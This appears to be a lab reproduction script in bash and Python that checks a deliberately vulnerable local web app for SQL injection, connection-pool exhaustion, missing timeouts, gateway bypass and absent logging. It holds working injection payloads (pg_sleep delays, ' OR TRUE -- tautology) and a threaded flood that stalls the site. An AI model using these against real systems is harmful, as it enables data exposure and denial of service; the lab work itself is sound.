#!/usr/bin/env bash
# vulnerable-main の4つの構造上の問題を、手元の Docker 環境（127.0.0.1）だけで再現する。
# 第三者が管理するシステムには絶対に実行しないこと。
set -euo pipefail

cd "${LAB_ROOT:-$(dirname "$0")/..}"
PORT="${LAB_PORT:-20620}"
DIRECT_PORT="${LAB_DIRECT_PORT:-20621}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(date +%s)$$"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# Docker Engine 28.0.0 未満では、127.0.0.1 に公開したポートへ同じ L2 セグメントの他端末から届く場合がある。
engine="$(docker version --format '{{.Server.Version}}' 2>/dev/null || true)"
engine_major="${engine%%.*}"
if ! [[ "$engine_major" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read the Docker Engine version (is the Docker daemon running?)" >&2
  exit 1
fi
if (( engine_major < 28 )); then
  if [[ "${LAB_ALLOW_OLD_ENGINE:-0}" != "1" ]]; then
    echo "ERROR: Docker Engine ${engine} is older than 28.0.0. Upgrade, or set LAB_ALLOW_OLD_ENGINE=1 only on an isolated machine." >&2
    exit 1
  fi
  echo "WARNING: Docker Engine ${engine} < 28.0.0 (LAB_ALLOW_OLD_ENGINE=1). Run only on an isolated machine." >&2
fi

echo "=== [0] Waiting for service readiness (${BASE_URL}/healthz) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/healthz" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-query-timeout-lab" and d.get("products_seeded")==8 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-query-timeout-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Layer 1: product search builds SQL by string concatenation ==="
python3 - "$BASE_URL" <<'PY'
import json, sys, time, urllib.error, urllib.parse, urllib.request

base = sys.argv[1]

def search(q, timeout=20):
    url = f"{base}/api/search?" + urllib.parse.urlencode({"q": q})
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode("utf-8")), time.monotonic() - t0
    except urllib.error.HTTPError as e:
        return e.code, None, time.monotonic() - t0

st, body, el = search("' || (SELECT '' FROM pg_sleep(4)) || '")
if st != 200 or el < 3.5:
    sys.exit(f"FAIL: expected injected pg_sleep(4) to delay the search >= 3.5s (status={st}, elapsed={el:.2f}s)")
print(f"REPRODUCED 1a: one search request held a DB connection for {el:.2f}s via an injected pg_sleep(4).")

st, body, _ = search("zz' OR TRUE --")
names = [x["name"] for x in (body or {}).get("items", [])]
if st != 200 or not any("LAB-HIDDEN-01" in n for n in names):
    sys.exit(f"FAIL: expected tautology to rewrite the WHERE clause and expose the non-public product (status={st}, names={names})")
print("REPRODUCED 1b: a quote in the search term rewrote the WHERE clause and returned a non-public product.")

st, body, _ = search("%")
if st != 200 or (body or {}).get("count") != 7:
    sys.exit(f"FAIL: expected '%' to act as a LIKE wildcard and match all 7 public products (status={st}, body={body})")
st, body, _ = search("'")
if st != 500:
    sys.exit(f"FAIL: expected a lone quote to break the SQL syntax (HTTP 500), got {st}")
print("REPRODUCED 1c: '%' matched every public product and a lone quote caused HTTP 500 (SQL syntax error).")
PY

echo "=== [2] Site-wide stall: heavy searches occupy the shared 3-connection pool ==="
python3 - "$BASE_URL" <<'PY'
import sys, threading, time, urllib.error, urllib.parse, urllib.request

base = sys.argv[1]
payload = urllib.parse.urlencode({"q": "' || (SELECT '' FROM pg_sleep(6)) || '"})

def heavy():
    try:
        urllib.request.urlopen(f"{base}/api/search?{payload}", timeout=30).read()
    except Exception:
        pass

threads = [threading.Thread(target=heavy) for _ in range(3)]
for t in threads:
    t.start()
time.sleep(1.0)

stalled = []
lock = threading.Lock()

def probe(path):
    t0 = time.monotonic()
    try:
        urllib.request.urlopen(f"{base}{path}", timeout=3).read()
        el = time.monotonic() - t0
        if el >= 2.5:
            with lock:
                stalled.append(f"{path} ({el:.2f}s)")
    except Exception:
        with lock:
            stalled.append(f"{path} (timed out after 3s)")

probes = [threading.Thread(target=probe, args=(p,)) for p in ("/products/1", "/healthz")]
for t in probes:
    t.start()
for t in probes + threads:
    t.join()
if len(stalled) != 2:
    sys.exit(f"FAIL: expected unrelated pages to stall while the pool was occupied, stalled={stalled}")
print(f"REPRODUCED 2: while 3 heavy searches ran, unrelated pages stalled: {', '.join(stalled)}")
PY

echo "=== [3] Layer 2: DB role has no statement_timeout and is SUPERUSER ==="
db_state="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SHOW statement_timeout").fetchone()[0], c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$db_state" != "0 True" ]]; then
  echo "FAIL: expected 'statement_timeout=0 usesuper=True' on vulnerable main, got '${db_state}'" >&2
  exit 1
fi
echo "REPRODUCED 3: statement_timeout=0 (unlimited) and the app role is SUPERUSER."

echo "=== [4] Layer 3: attack strings pass the gateway, and a direct backend port bypasses it ==="
marker="zq3repro${RUN_ID}"
code="$(curl -sS -o /dev/null -w '%{http_code}' -m 10 -G --data-urlencode "q=${marker}' OR '1'='1' --" "${BASE_URL}/api/search")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected the attack-like request to pass the gateway (HTTP 200), got ${code}" >&2
  exit 1
fi
sleep 1
docker compose logs --no-color api > "$TMP_DIR/api.log"
if ! grep -qF "$marker" "$TMP_DIR/api.log"; then
  echo "FAIL: expected the attack-like request (${marker}) to reach the api container" >&2
  exit 1
fi
direct="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/healthz" || true)"
if ! printf '%s' "$direct" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-query-timeout-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-query-timeout-lab" >&2
  exit 1
fi
echo "REPRODUCED 4: the attack-like request reached the app, and direct port ${DIRECT_PORT} is open."

echo "=== [5] Layer 4: no gateway access log and no slow-query log ==="
marker4="zq4repro${RUN_ID}"
curl -fsS -o /dev/null -m 5 "${BASE_URL}/api/search?q=${marker4}"
sleep 1
docker compose logs --no-color gateway > "$TMP_DIR/gw.log"
if grep -qF "$marker4" "$TMP_DIR/gw.log"; then
  echo "FAIL: expected no gateway access log on vulnerable main" >&2
  exit 1
fi
slowlog="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SHOW log_min_duration_statement").fetchone()[0])')"
if [[ "$slowlog" != "-1" ]]; then
  echo "FAIL: expected log_min_duration_statement=-1 on vulnerable main, got ${slowlog}" >&2
  exit 1
fi
echo "REPRODUCED 5: request ${marker4} left no gateway access log, and log_min_duration_statement=-1 (disabled)."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
